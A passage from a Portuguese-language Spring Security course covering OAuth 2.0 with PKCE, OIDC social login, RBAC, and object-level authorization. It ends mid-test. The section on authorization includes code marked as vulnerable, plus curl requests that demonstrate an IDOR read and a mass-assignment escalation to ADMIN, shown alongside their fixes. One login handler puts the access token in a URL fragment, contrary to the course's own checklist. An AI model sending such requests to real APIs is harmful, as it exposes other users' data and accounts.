### Mapeando papéis do Keycloak

```java title="src/main/java/br/com/loja/config/KeycloakConversor.java"
@Bean
JwtAuthenticationConverter keycloakConverter() {
    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(jwt -> {
        Collection<GrantedAuthority> escopos =
            new JwtGrantedAuthoritiesConverter().convert(jwt);          // SCOPE_*

        Map<String, Object> realm = jwt.getClaim("realm_access");
        @SuppressWarnings("unchecked")
        List<String> roles = realm == null
            ? List.of()
            : (List<String>) realm.getOrDefault("roles", List.of());

        var todas = new ArrayList<GrantedAuthority>(Objects.requireNonNull(escopos));
        roles.forEach(r -> todas.add(new SimpleGrantedAuthority("ROLE_" + r.toUpperCase())));
        return todas;
    });
    return conversor;
}
```

### Emitir tokens você mesmo?

Você **pode**: o Spring Authorization Server implementa OAuth 2.1 e OIDC. Mas operar um servidor de autorização envolve rotação de chaves, consentimento, registro de clientes, revogação e conformidade.

:::aviso Não reinvente identidade
Se um produto maduro (Keycloak, Auth0, Okta, Cognito, Entra ID) resolve, use-o e deixe a sua API como *Resource Server*. Escreva o seu próprio login local (aulas 2 a 7) quando o escopo for um sistema só.
:::

:::mapa Mapa mental
Quatro papéis: dono, cliente, servidor de autorização, servidor de recursos.
Com usuário: **Authorization Code + PKCE**. Sem usuário: **Client Credentials**.
*Implicit* e *Password* estão obsoletos.
`issuer-uri` entrega descoberta e JWKS de graça.
Scopes são permissões do **token**; papéis são permissões do **usuário** — e os dois convivem.
:::

```quiz
P: OAuth 2.0 resolve autenticação?
+ Não: ele trata de autorização delegada; identidade é papel do OpenID Connect
- Sim, é o padrão de login da web
- Sim, desde que use PKCE
- Apenas com Client Credentials
> Usar OAuth puro como login é o erro conceitual mais comum na área.

P: Qual fluxo usar para um serviço que chama outro, sem usuário envolvido?
- Authorization Code
+ Client Credentials
- Implicit
- Password
> O token representa o próprio serviço, e as permissões vêm dos scopes concedidos ao cliente.

P: Por que o fluxo Implicit foi abandonado?
+ Porque devolve o token diretamente na URL, onde ele fica em histórico, logs e referrers
- Porque é lento
- Porque não suporta refresh token
- Porque exige client secret
> Authorization Code + PKCE oferece a mesma conveniência sem expor o token.

P: O que `issuer-uri` configura automaticamente em um Resource Server?
+ Descoberta dos endpoints, busca das chaves públicas no JWKS e validação de assinatura, `iss` e `exp`
- Apenas o endereço do servidor de autorização
- O client secret
- Os papéis do usuário
> É o caminho mais curto entre "tenho um provedor" e "minha API valida tokens dele".
```

---

## 9. Authorization Code + PKCE, passo a passo

Este é o fluxo que você vai usar sempre que houver um usuário. Vale entender cada parâmetro: é o que permite revisar uma integração e achar o erro.

### O fluxo completo

```text title="os nove passos"
 Usuário/Navegador        Client (seu app)         Auth Server          Resource Server (API)
        │                        │                       │                       │
        │ 1. clica "Entrar"      │                       │                       │
        │───────────────────────►│                       │                       │
        │                        │ 2. gera code_verifier (aleatório)             │
        │                        │    code_challenge = SHA256(code_verifier)     │
        │ 3. redireciona ──────────────────────────────► │                       │
        │    /authorize?response_type=code&client_id=…&redirect_uri=…            │
        │               &scope=…&state=XYZ&code_challenge=…&code_challenge_method=S256
        │ 4. usuário faz login e consente no servidor de autorização             │
        │ ◄──── 5. redireciona para redirect_uri?code=ABC&state=XYZ              │
        │───────────────────────►│                       │                       │
        │                        │ 6. confere o state    │                       │
        │                        │ 7. POST /token (code, code_verifier, client_id)
        │                        │──────────────────────►│                       │
        │                        │ ◄── 8. access_token (+ refresh, + id_token)   │
        │                        │ 9. GET /api/recurso  Authorization: Bearer …  │
        │                        │──────────────────────────────────────────────►│
```

### Por que cada parâmetro existe

| Parâmetro | Protege contra |
| --- | --- |
| `code` em vez de token | Token nunca passa pela barra de endereço |
| `state` | CSRF no fluxo de login: a resposta é amarrada ao pedido |
| `code_challenge` / `code_verifier` (PKCE) | Interceptação do `code` por outro aplicativo |
| `redirect_uri` exata | Desvio do `code` para um site do atacante |
| `scope` | Excesso de permissão |

### PKCE na mão

```java title="src/main/java/br/com/loja/exemplo/Pkce.java"
// 1) no início do fluxo, o cliente gera:
byte[] bytes = new byte[32];
new SecureRandom().nextBytes(bytes);
String codeVerifier = Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);

// 2) e deriva o desafio:
String codeChallenge = Base64.getUrlEncoder().withoutPadding().encodeToString(
    MessageDigest.getInstance("SHA-256")
        .digest(codeVerifier.getBytes(StandardCharsets.US_ASCII)));
```

```text title="requisição de autorização"
GET /authorize
  ?response_type=code
  &client_id=loja-web
  &redirect_uri=https://app.loja.com/callback     ← cadastrada, exata, sem curinga
  &scope=openid%20profile%20email
  &state=aG9qZS1lLXVtLWRpYS1ib20                  ← aleatório, conferido na volta
  &code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM
  &code_challenge_method=S256
```

```bash title="terminal — troca do código pelo token"
curl -X POST https://auth.loja.com/token \
  -d grant_type=authorization_code \
  -d code=$CODE \
  -d redirect_uri=https://app.loja.com/callback \
  -d client_id=loja-web \
  -d code_verifier=$CODE_VERIFIER
```

:::bastidor O que o PKCE impede
Em um celular, um aplicativo malicioso pode registrar o mesmo esquema de URL e interceptar o `code` na volta. Sem PKCE, ele trocaria o código por um token. Com PKCE, a troca exige o `code_verifier`, que nunca saiu do aplicativo legítimo.
:::

### No Spring, como cliente

```yaml title="src/main/resources/application.yml"
spring:
  security:
    oauth2:
      client:
        registration:
          keycloak:
            client-id: loja-web
            client-secret: ${KC_SECRET}
            scope: openid, profile, email
            authorization-grant-type: authorization_code
            redirect-uri: "{baseUrl}/login/oauth2/code/{registrationId}"
        provider:
          keycloak:
            issuer-uri: http://localhost:8081/realms/loja
```

```java title="src/main/java/br/com/loja/config/OAuthClientConfig.java"
@Bean
SecurityFilterChain web(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(a -> a
            .requestMatchers("/", "/login", "/erro").permitAll()
            .anyRequest().authenticated())
        .oauth2Login(o -> o
            .loginPage("/login")
            .defaultSuccessUrl("/painel", true)
            .failureUrl("/login?erro"));
    return http.build();
}
```

O Spring gera `/oauth2/authorization/keycloak`, cria e confere o `state`, aplica PKCE quando o cliente é público, trata o *callback* e troca o código. Você não escreve nada disso.

### Chamando outra API em nome do usuário

```java title="src/main/java/br/com/loja/integracao/ReposController.java"
@GetMapping("/api/meus-repos")
List<Map<String, Object>> repos(
        @RegisteredOAuth2AuthorizedClient("github") OAuth2AuthorizedClient cliente) {

    return RestClient.create()
        .get().uri("https://api.github.com/user/repos")
        .header(HttpHeaders.AUTHORIZATION, "Bearer " + cliente.getAccessToken().getTokenValue())
        .retrieve()
        .body(new ParameterizedTypeReference<>() {});
}
```

### Revisão de uma integração

```text title="checklist"
[ ] Fluxo é Authorization Code + PKCE (nunca Implicit nem Password)
[ ] redirect_uri cadastrada, exata, https, sem curinga
[ ] state gerado por requisição e conferido na volta
[ ] client_secret só em cliente confidencial (servidor), nunca em SPA ou mobile
[ ] scopes mínimos e específicos
[ ] a API valida iss, aud, exp e o scope exigido
[ ] access token curto; refresh com rotação
[ ] token nunca aparece em URL, log ou mensagem de erro
```

:::erro `redirect_uri` com curinga
`https://app.loja.com/*` parece conveniente e é uma porta aberta: qualquer caminho da aplicação — inclusive um com redirecionamento aberto — pode virar destino do `code`.
:::

:::mapa Mapa mental
O `code` passa pelo navegador; o **token** só pelo canal de trás.
`state` protege contra CSRF; **PKCE** protege o `code` contra interceptação.
`redirect_uri` exata, sem curinga, é parte da segurança.
No Spring, `oauth2Login` implementa o fluxo inteiro — o seu trabalho é a configuração e a revisão.
:::

```quiz
P: Para que serve o parâmetro `state`?
+ Para amarrar a resposta ao pedido original, prevenindo CSRF no fluxo de login
- Para guardar a página de destino depois do login
- Para identificar o usuário
- Para assinar o código de autorização
> Ele pode até carregar o destino, mas a função de segurança é a verificação na volta.

P: O que o PKCE impede, que o `state` sozinho não impede?
+ Que outro aplicativo que intercepte o `code` consiga trocá-lo por um token
- Ataques de força bruta na senha
- Que o token expire cedo demais
- Que o usuário veja o token
> O `code_verifier` nunca sai do cliente legítimo, então o `code` sozinho não tem valor.

P: Por que `client_secret` não deve existir em uma SPA?
+ Porque todo o código de uma SPA é público, então o segredo deixaria de ser segredo
- Porque SPAs não suportam OAuth
- Porque o navegador bloqueia o cabeçalho
- Porque o secret expira rápido demais
> É exatamente o problema que o PKCE resolve para clientes públicos.

P: Qual é o risco de aceitar `redirect_uri` com curinga?
+ O `code` pode ser desviado para um caminho controlado pelo atacante dentro do domínio
- Aumenta a latência do login
- Impede o uso de HTTPS
- Invalida o `state`
> Combinado com um redirecionamento aberto na aplicação, o código vaza para fora do domínio.
```

---

## 10. OpenID Connect e login social

OIDC é uma camada de identidade sobre o OAuth 2.0. Se o OAuth responde "este app pode acessar X?", o OIDC acrescenta "**quem** é o usuário que acabou de entrar?".

### O que o OIDC acrescenta

| Elemento | Descrição |
| --- | --- |
| **ID Token** | Um JWT que descreve a **autenticação** (`sub`, `name`, `email`, `nonce`…) |
| Scope `openid` | Obrigatório: é ele que liga o OIDC |
| **UserInfo** | Endpoint com mais dados do usuário |
| **Discovery** | `/.well-known/openid-configuration` lista endpoints e chaves |
| **JWKS** | Chaves públicas para validar assinaturas |

### ID token ≠ access token

| | ID Token | Access Token |
| --- | --- | --- |
| Para quem | O **client** (seu app) | A **API** |
| Serve para | Saber **quem** logou | **Acessar** recursos |
| Enviar à API? | **Não** | **Sim** |
| Formato | Sempre JWT | JWT ou opaco |

:::erro Mandar o ID token para a API
É o erro mais comum em integrações OIDC. O ID token é destinado ao cliente, tem audiência diferente e não representa autorização de acesso.
:::

```json title="um ID token típico"
{
  "iss": "https://accounts.google.com",
  "sub": "110169484474386276334",
  "aud": "meu-client-id",
  "exp": 1797993600,
  "iat": 1797990000,
  "nonce": "n-0S6_WzA2Mj",
  "email": "ana@exemplo.com",
  "email_verified": true,
  "name": "Ana Souza"
}
```

### Configuração com vários provedores

```yaml title="src/main/resources/application.yml"
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope: openid, profile, email
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
            scope: read:user, user:email
          keycloak:
            client-id: loja-web
            client-secret: ${KC_SECRET}
            scope: openid, profile, email
        provider:
          keycloak:
            issuer-uri: http://localhost:8081/realms/loja
```

```html title="src/main/resources/templates/login.html"
<a href="/oauth2/authorization/google">Entrar com Google</a>
<a href="/oauth2/authorization/github">Entrar com GitHub</a>
<a href="/oauth2/authorization/keycloak">Entrar com a conta corporativa</a>
```

### Vinculando a conta externa à local

```sql title="src/main/resources/db/migration/V22__identidade_externa.sql"
create table identidade_externa (
  id          bigint       generated always as identity primary key,
  usuario_id  bigint       not null references usuario(id) on delete cascade,
  provedor    varchar(40)  not null,
  sub         varchar(255) not null,
  vinculado_em timestamptz not null default now(),
  constraint uk_identidade unique (provedor, sub)       -- a chave real é o PAR
);
```

```java title="src/main/java/br/com/loja/auth/OidcVinculoService.java"
@Service
public class OidcVinculoService extends OidcUserService {

    private final UsuarioRepository usuarios;
    private final IdentidadeExternaRepository identidades;

    @Override
    @Transactional
    public OidcUser loadUser(OidcUserRequest req) {
        OidcUser oidc = super.loadUser(req);
        String provedor = req.getClientRegistration().getRegistrationId();
        String sub = oidc.getSubject();

        Usuario usuario = identidades.findByProvedorAndSub(provedor, sub)
            .map(IdentidadeExterna::getUsuario)
            .orElseGet(() -> vincularOuCriar(provedor, sub, oidc));

        if (!usuario.isAtivo()) throw new DisabledException("conta desativada");

        return new DefaultOidcUser(authoritiesDe(usuario), oidc.getIdToken(), oidc.getUserInfo(), "sub");
    }

    private Usuario vincularOuCriar(String provedor, String sub, OidcUser oidc) {
        boolean verificado = Boolean.TRUE.equals(oidc.getEmailVerified());

        Usuario usuario = (verificado                                   // ① o ponto crítico
                ? usuarios.findByEmailIgnoreCase(oidc.getEmail())
                : Optional.<Usuario>empty())
            .orElseGet(() -> usuarios.save(Usuario.externo(oidc.getEmail(), oidc.getFullName())));

        identidades.save(new IdentidadeExterna(usuario, provedor, sub));
        return usuario;
    }
}
```

:::erro Vincular por e-mail não verificado
Se o provedor não confirmou o e-mail, qualquer pessoa pode criar uma conta lá com o e-mail da vítima e, ao entrar pelo login social, assumir a conta local. **Só vincule quando `email_verified` for verdadeiro.**
:::

:::dica Identifique pelo par (`iss`, `sub`)
O e-mail muda; o `sub` é estável dentro do provedor. Dois provedores podem usar o mesmo `sub`, por isso a chave é o par.
:::

### Trocando o login social pelo seu próprio token

Padrão comum em SPA: o usuário entra pelo Google e a sua API devolve **o seu** JWT.

```java title="src/main/java/br/com/loja/auth/SucessoOidcHandler.java"
@Component
public class SucessoOidcHandler implements AuthenticationSuccessHandler {

    private final TokenService tokens;
    private final UsuarioDetailsService usuarios;

    @Override
    public void onAuthenticationSuccess(HttpServletRequest req, HttpServletResponse res,
                                        Authentication auth) throws IOException {
        var usuario = usuarios.carregarPorOidc(auth);
        var par = tokens.emitirPar(usuario, null);

        ResponseCookie refresh = ResponseCookie.from("refresh", par.refreshToken())
            .httpOnly(true).secure(true).sameSite("Strict").path("/api/auth/refresh").build();
        res.addHeader(HttpHeaders.SET_COOKIE, refresh.toString());

        res.sendRedirect("https://app.loja.com/login/ok#access=" + par.accessToken());
    }
}
```

### Logout que encerra os dois lados

```java title="src/main/java/br/com/loja/config/LogoutConfig.java"
@Bean
LogoutSuccessHandler oidcLogout(ClientRegistrationRepository registros) {
    var handler = new OidcClientInitiatedLogoutSuccessHandler(registros);
    handler.setPostLogoutRedirectUri("{baseUrl}/");
    return handler;
}
```

### Mapa de decisão

```text
Usuários próprios, um sistema só          → login local + JWT próprio (aulas 2 a 7)
"Entrar com Google/GitHub"                 → OIDC como OAuth2 Client (esta aula)
Várias aplicações, um login só             → provedor central (Keycloak, Entra, Okta)
Serviço chamando serviço                   → Client Credentials (aula 8)
API recebendo tokens de um provedor        → Resource Server com issuer-uri (aula 6)
```

:::mapa Mapa mental
OIDC = OAuth 2.0 + identidade, com `openid` no scope e um **ID token** para o cliente.
ID token descreve o login; access token acessa recursos — e nunca se trocam de lugar.
Identidade externa se guarda por (`provedor`, `sub`), não por e-mail.
Vincular contas exige `email_verified`.
:::

```quiz
P: Qual é a diferença essencial entre ID token e access token?
+ O ID token descreve a autenticação e é destinado ao cliente; o access token autoriza chamadas à API
- O ID token é opaco e o access token é JWT
- O ID token dura mais
- Não há diferença prática
> Enviar o ID token à API é um erro clássico: ele tem outra audiência e outro propósito.

P: Por que identificar o usuário externo pelo par (`provedor`, `sub`) e não pelo e-mail?
+ Porque o e-mail pode mudar, enquanto o `sub` é estável dentro do provedor
- Porque o e-mail não vem no ID token
- Porque o `sub` é criptografado
- Porque o e-mail é maior
> E porque dois provedores diferentes podem, em tese, emitir o mesmo `sub`.

P: Qual é o risco de vincular automaticamente a conta local quando `email_verified` é falso?
+ Um atacante cria conta no provedor com o e-mail da vítima e assume a conta local
- O usuário recebe dois e-mails de boas-vindas
- O login fica mais lento
- O token expira cedo
> É uma tomada de conta completa, sem precisar da senha da vítima.

P: Para que serve o `nonce` no OIDC?
+ Para impedir a reutilização (*replay*) de um ID token interceptado
- Para identificar o cliente
- Para assinar o token
- Para renovar o access token
> O cliente gera o `nonce`, ele volta dentro do ID token, e o cliente confere se é o mesmo.
```

---

## 11. RBAC: papéis e permissões

Com a identidade resolvida, vem a pergunta seguinte: o que cada pessoa pode fazer? RBAC organiza isso em papéis, em vez de permissões soltas por usuário.

```text title="o modelo"
Usuário ──(tem)──► Papel ──(concede)──► Permissão
  Ana               GERENTE             pedido:ler, pedido:cancelar, relatorio:ver
  Bruno             ATENDENTE           pedido:ler, pedido:criar
```

### A pegadinha do `ROLE_`

| Você escreve | O Spring procura |
| --- | --- |
| `hasRole("ADMIN")` | authority `ROLE_ADMIN` |
| `hasAuthority("ROLE_ADMIN")` | authority `ROLE_ADMIN` |
| `hasAuthority("pedido:cancelar")` | authority `pedido:cancelar` |
| `hasAnyRole("ADMIN","GERENTE")` | `ROLE_ADMIN` **ou** `ROLE_GERENTE` |

:::erro `hasRole("ROLE_ADMIN")`
O Spring acrescenta o prefixo sozinho, então isso procura `ROLE_ROLE_ADMIN` e nega acesso a todo mundo — sem nenhum erro no log que explique.
:::

Convenção prática: **papéis** (`ROLE_*`) para perfis grosseiros, **authorities finas** (`recurso:ação`) para permissões específicas.

### O modelo no banco

```sql title="src/main/resources/db/migration/V23__permissoes.sql"
create table permissao (
  id   bigint      generated always as identity primary key,
  nome varchar(60) not null unique                  -- recurso:acao
);

create table papel_permissao (
  papel_id     bigint not null references papel(id)     on delete cascade,
  permissao_id bigint not null references permissao(id) on delete cascade,
  primary key (papel_id, permissao_id)
);

insert into permissao (nome) values
  ('pedido:ler'), ('pedido:criar'), ('pedido:cancelar'),
  ('produto:ler'), ('produto:escrever'),
  ('usuario:ler'), ('usuario:escrever'), ('relatorio:ver');

insert into papel_permissao (papel_id, permissao_id)
select p.id, pe.id from papel p, permissao pe where p.nome = 'ADMIN';

insert into papel_permissao (papel_id, permissao_id)
select p.id, pe.id from papel p
join permissao pe on pe.nome in
  ('pedido:ler','pedido:criar','pedido:cancelar','produto:ler','relatorio:ver')
where p.nome = 'GERENTE';
```

### A matriz: documente antes de codar

| Operação | USER | GERENTE | ADMIN |
| --- | --- | --- | --- |
| Ver o próprio pedido | ✓ | ✓ | ✓ |
| Ver pedido de qualquer um | ✗ | ✓ | ✓ |
| Criar pedido | ✓ | ✓ | ✓ |
| Cancelar pedido | Só o próprio, em 24 h | ✓ | ✓ |
| Cadastrar produto | ✗ | ✗ | ✓ |
| Ver relatórios | ✗ | ✓ | ✓ |
| Gerenciar usuários | ✗ | ✗ | ✓ |

Essa tabela é o que você traduz em código e o que o revisor confere. Sem ela, cada rota vira uma decisão improvisada.

### Papéis e permissões no token

```java title="src/main/java/br/com/loja/config/JwtConversorConfig.java"
@Bean
JwtAuthenticationConverter conversor() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");
    authorities.setAuthorityPrefix("ROLE_");

    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(jwt -> {
        var lista = new ArrayList<GrantedAuthority>(
            Objects.requireNonNull(authorities.convert(jwt)));

        List<String> perms = jwt.getClaimAsStringList("perms");
        if (perms != null) perms.forEach(p -> lista.add(new SimpleGrantedAuthority(p)));
        return lista;
    });
    return conversor;
}
```

:::dica Token não é lugar para 200 permissões
Cada requisição carrega o token inteiro. Um meio-termo comum: papéis no token, permissões resolvidas no servidor com cache (Fase 5, aula 20).
:::

### Regras por rota

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/auth/**").permitAll()
    .requestMatchers(HttpMethod.GET,    "/api/produtos/**").hasAuthority("produto:ler")
    .requestMatchers(HttpMethod.POST,   "/api/produtos/**").hasAuthority("produto:escrever")
    .requestMatchers(HttpMethod.DELETE, "/api/produtos/**").hasRole("ADMIN")
    .requestMatchers("/api/relatorios/**").hasAnyRole("GERENTE", "ADMIN")
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    .anyRequest().authenticated());
```

### Hierarquia

```java title="src/main/java/br/com/loja/config/HierarquiaConfig.java"
@Bean
static RoleHierarchy roleHierarchy() {
    return RoleHierarchyImpl.fromHierarchy("""
        ROLE_ADMIN > ROLE_GERENTE
        ROLE_GERENTE > ROLE_USER
        """);
}

@Bean
static MethodSecurityExpressionHandler methodSecurityExpressionHandler(RoleHierarchy hierarquia) {
    var handler = new DefaultMethodSecurityExpressionHandler();
    handler.setRoleHierarchy(hierarquia);          // faz @PreAuthorize respeitar a hierarquia
    return handler;
}
```

:::nota Confira a API da sua versão
`RoleHierarchyImpl.fromHierarchy` e a forma de ligar a hierarquia a `authorizeHttpRequests` mudaram entre versões do Spring Security.
:::

### Administrando papéis, com cuidado

```java title="src/main/java/br/com/loja/admin/AdminUsuarioService.java"
@Transactional
@PreAuthorize("hasRole('ADMIN')")
public UsuarioResumo definirPapeis(Long alvoId, Set<String> nomes, Long autorId) {

    if (alvoId.equals(autorId) && !nomes.contains("ADMIN")) {
        throw new RegraDeNegocio("Você não pode remover o próprio papel de administrador");
    }

    Usuario alvo = repo.findById(alvoId).orElseThrow();
    Set<Papel> novos = papeis.findByNomeIn(nomes);
    if (novos.size() != nomes.size()) throw new RegraDeNegocio("Papel inexistente");

    auditoria.registrar("PAPEIS_ALTERADOS", autorId,
        Map.of("alvo", alvoId, "de", alvo.nomesDosPapeis(), "para", nomes));

    alvo.definirPapeis(novos);
    alvo.incrementarTokenVersion();          // ① o token antigo ainda carrega os papéis antigos
    return UsuarioResumo.de(alvo);
}
```

```anotacao
4-6: impedir que o último administrador se rebaixe evita um sistema sem ninguém que possa administrá-lo.
13-14: toda mudança de permissão é auditada, com autor, alvo e valores antes e depois.
17: sem isso, o usuário rebaixado continua com os papéis antigos até o token expirar.
```

### Quando RBAC fica pequeno

RBAC responde "que **tipo** de usuário pode que **tipo** de operação". Ele não responde:

- "Esta pessoa pode ver **este** pedido?" → posse do dado (próxima aula)
- "Só em horário comercial" ou "só da rede da empresa" → contexto, território do ABAC

```java title="src/main/java/br/com/loja/pedido/AprovacaoService.java"
// RBAC puro
@PreAuthorize("hasRole('GERENTE')")
public void aprovar(Long pedidoId) { }

// ABAC: a decisão depende de atributos
@PreAuthorize("""
    hasRole('GERENTE')
    and #valor <= @limites.deAprovacaoPara(authentication.name)
    and @calendario.emHorarioComercial()
    """)
public void aprovarComLimite(Long pedidoId, BigDecimal valor) { }
```

:::mapa Mapa mental
Papel agrupa permissões; usuário recebe papéis. Administração vira trocar papel, não revisar telas.
`hasRole` acrescenta `ROLE_`; `hasAuthority` compara exatamente.
Documente a matriz de permissões: ela é o contrato que o código implementa.
Mudou o papel, invalide o token.
RBAC não resolve posse do dado nem contexto.
:::

```quiz
P: Por que `hasRole("ROLE_ADMIN")` nega acesso a todos?
+ Porque o Spring acrescenta o prefixo e passa a procurar `ROLE_ROLE_ADMIN`
- Porque `hasRole` não aceita sublinhado
- Porque falta `@EnableMethodSecurity`
- Porque o papel precisa estar em minúsculas
> Use `hasRole("ADMIN")` ou `hasAuthority("ROLE_ADMIN")`, nunca os dois juntos.

P: Um administrador rebaixa um usuário para `USER`. Por que incrementar a versão do token?
+ Porque o token já emitido continua carregando o papel antigo até expirar
- Para registrar a mudança na auditoria
- Para forçar a atualização do cache de permissões do banco
- Porque o Spring exige ao alterar authorities
> Sem isso, existe uma janela em que a pessoa rebaixada ainda age como antes.

P: Qual é o limite do RBAC?
+ Ele não decide sobre **qual** registro específico a pessoa pode acessar
- Ele não suporta mais de três papéis
- Ele não funciona com JWT
- Ele exige hierarquia
> Posse do dado e contexto exigem autorização em nível de método ou de consulta.

P: Por que documentar a matriz de permissões antes de codar?
+ Porque ela vira o contrato que o código implementa e o revisor confere
- Porque o Spring gera a configuração a partir dela
- Porque é exigência da LGPD
- Para o front-end esconder botões
> Sem a matriz, cada rota recebe uma decisão improvisada — e algumas ficam sem decisão nenhuma.
```

---

## 12. Autorização de método e posse do dado

A falha número um em APIs não é falta de login: é usuário autenticado acessando o dado de outro. Esta aula trata disso.

:::definicao BOLA / IDOR
*Broken Object Level Authorization*: a API verifica **quem** é o usuário, mas não verifica se **aquele objeto** pertence a ele. Trocar o número na URL é o ataque completo.
:::

### Reproduzindo

```java title="src/main/java/br/com/loja/pedido/PedidoController.java"
// ❌ VULNERÁVEL
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id) {
    return PedidoDto.de(repo.findById(id).orElseThrow());
}
```

```bash title="terminal"
curl -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/1   # dela:    200
curl -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/2   # do Bruno: 200 ← falha
```

### Correção 1: o dono entra na consulta

```java title="src/main/java/br/com/loja/pedido/PedidoRepository.java"
public interface PedidoRepository extends JpaRepository<Pedido, Long> {
    Optional<Pedido> findByIdAndClienteId(Long id, Long clienteId);
    Page<Pedido> findByClienteId(Long clienteId, Pageable pageable);
    boolean existsByIdAndClienteId(Long id, Long clienteId);
}
```

```java title="src/main/java/br/com/loja/pedido/PedidoController.java"
// ✅ o dado de outro NEM É CARREGADO
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id, @AuthenticationPrincipal UsuarioAutenticado u) {
    return repo.findByIdAndClienteId(id, u.getId())
        .map(PedidoDto::de)
        .orElseThrow(() -> new RecursoNaoEncontrado("pedido", id));     // 404, não 403
}
```

:::dica Por que 404 e não 403
Responder 403 confirma que o pedido 2 existe. Em uma API pública, isso já é vazamento de informação: dá para mapear quantos pedidos existem e em que faixa de ids.
:::

### Correção 2: bean de autorização

```java title="src/main/java/br/com/loja/pedido/PedidoAuthorization.java"
@Component("pedidoAuth")
public class PedidoAuthorization {

    private final PedidoRepository repo;

    public PedidoAuthorization(PedidoRepository repo) { this.repo = repo; }

    public boolean ehDono(Long pedidoId, Authentication auth) {
        return auth.getPrincipal() instanceof UsuarioAutenticado u
            && repo.existsByIdAndClienteId(pedidoId, u.getId());
    }

    public boolean podeCancelar(Long pedidoId, Authentication auth) {
        return repo.findById(pedidoId)
            .filter(p -> p.getStatus() == StatusPedido.PENDENTE)
            .filter(p -> p.getCriadoEm().isAfter(Instant.now().minus(Duration.ofHours(24))))
            .map(p -> ehDono(pedidoId, auth))
            .orElse(false);
    }
}
```

```java title="src/main/java/br/com/loja/pedido/PedidoService.java"
@Service
public class PedidoService {

    @PreAuthorize("hasRole('ADMIN') or @pedidoAuth.ehDono(#id, authentication)")
    public PedidoDto detalhar(Long id) { /* … */ }

    @PreAuthorize("hasRole('GERENTE') or @pedidoAuth.podeCancelar(#id, authentication)")
    public void cancelar(Long id) { /* … */ }

    @PostAuthorize("returnObject.clienteId == principal.id or hasRole('ADMIN')")
    public PedidoDto porCodigo(String codigo) { /* … */ }
}
```

```java title="src/main/java/br/com/loja/config/MethodSecurityConfig.java"
@Configuration
@EnableMethodSecurity           // ① sem isto, @PreAuthorize é DECORAÇÃO
class MethodSecurityConfig {}
```

:::erro Esquecer `@EnableMethodSecurity`
As anotações não dão erro: simplesmente não fazem nada. A rota fica aberta e nada no log avisa. É por isso que o teste negativo (abaixo) é obrigatório.
:::

### Expressões disponíveis

| Expressão | Significado |
| --- | --- |
| `hasRole('ADMIN')`, `hasAnyRole(...)` | Papéis |
| `hasAuthority('x')` | Authority exata |
| `isAuthenticated()`, `permitAll()`, `denyAll()` | Estado |
| `authentication.name` | Login do usuário |
| `principal` | O objeto principal |
| `#parametro` | Valor de um parâmetro do método |
| `@bean.metodo(...)` | Chama um bean seu |
| `returnObject` | Retorno (só em `@PostAuthorize`) |

### Nunca confie no identificador do cliente

```java title="src/main/java/br/com/loja/pedido/PedidoController.java"
// ❌ o cliente diz quem ele é
@GetMapping("/api/pedidos")
List<PedidoDto> listar(@RequestParam Long clienteId) { /* troque o id e veja os pedidos de outro */ }

// ✅ a identidade vem do token
@GetMapping("/api/pedidos")
Page<PedidoDto> listar(@AuthenticationPrincipal UsuarioAutenticado u,
                       @PageableDefault Pageable pageable) {
    return repo.findByClienteId(u.getId(), pageable).map(PedidoDto::de);
}
```

### Mass assignment

```java title="src/main/java/br/com/loja/usuario/UsuarioController.java"
// ❌ aceita qualquer campo da entidade
@PostMapping("/api/usuarios")
Usuario criar(@RequestBody Usuario u) { return repo.save(u); }
```

```bash title="terminal — o ataque"
curl -X POST localhost:8080/api/usuarios -H 'Content-Type: application/json' \
  -d '{"email":"x@x.com","senhaHash":"…","papeis":[{"nome":"ADMIN"}],"ativo":true}'
```

```java title="src/main/java/br/com/loja/usuario/CriarUsuarioRequest.java"
// ✅ DTO fechado: o papel vem do servidor
public record CriarUsuarioRequest(@NotBlank @Email String email,
                                  @NotBlank @Size(min = 12, max = 64) String senha,
                                  @NotBlank String nome) {}
```

```yaml title="src/main/resources/application.yml"
spring:
  jackson:
    deserialization:
      fail-on-unknown-properties: true      # recusa campos inesperados
```

### Autorização em nível de campo

```java title="src/main/java/br/com/loja/rh/FuncionarioController.java"
@GetMapping("/api/funcionarios/{id}")
Object detalhar(@PathVariable Long id, Authentication auth) {
    Funcionario f = service.porId(id);
    boolean rh = auth.getAuthorities().stream()
        .map(GrantedAuthority::getAuthority)
        .anyMatch(a -> a.equals("ROLE_RH") || a.equals("ROLE_ADMIN"));
    return rh ? FuncionarioRh.de(f) : FuncionarioPublico.de(f);      // DTOs diferentes
}
```

### Os testes que provam as negativas

```java title="src/test/java/br/com/loja/seguranca/AutorizacaoIT.java"
@SpringBootTest
@AutoConfigureMockMvc
class AutorizacaoIT {

    @Autowired MockMvc mvc;

    @Test void semTokenDa401() throws Exception {
        mvc.perform(get("/api/pedidos/1")).andExpect(status().isUnauthorized());
    }

    @Test void donoLe() throws Exception {
        mvc.perform(get("/api/pedidos/1").with(jwt().jwt(j -> j.subject("1"))))
           .andExpect(status().isOk());
    }

    @Test void naoDonoRecebe404() throws Exception {
        mvc.perform(get("/api/pedidos/1").with(jwt().jwt(j -> j.subject("2"))))
           .andExpect(status().isNotFound());              // não revela a existência
    }

    @Test void userNaoCadastraProduto() throws Exception {
        mvc.perform(post("/api/produtos")
                .with(jwt().authorities(new SimpleGrantedAuthority("ROLE_USER")))
                .contentType(MediaType.APPLICATION_JSON).content("{}"))
           .andExpect(status().isForbidden());
    }

    @Test void papelNoCorpoEhIgnorado() throws Exception {
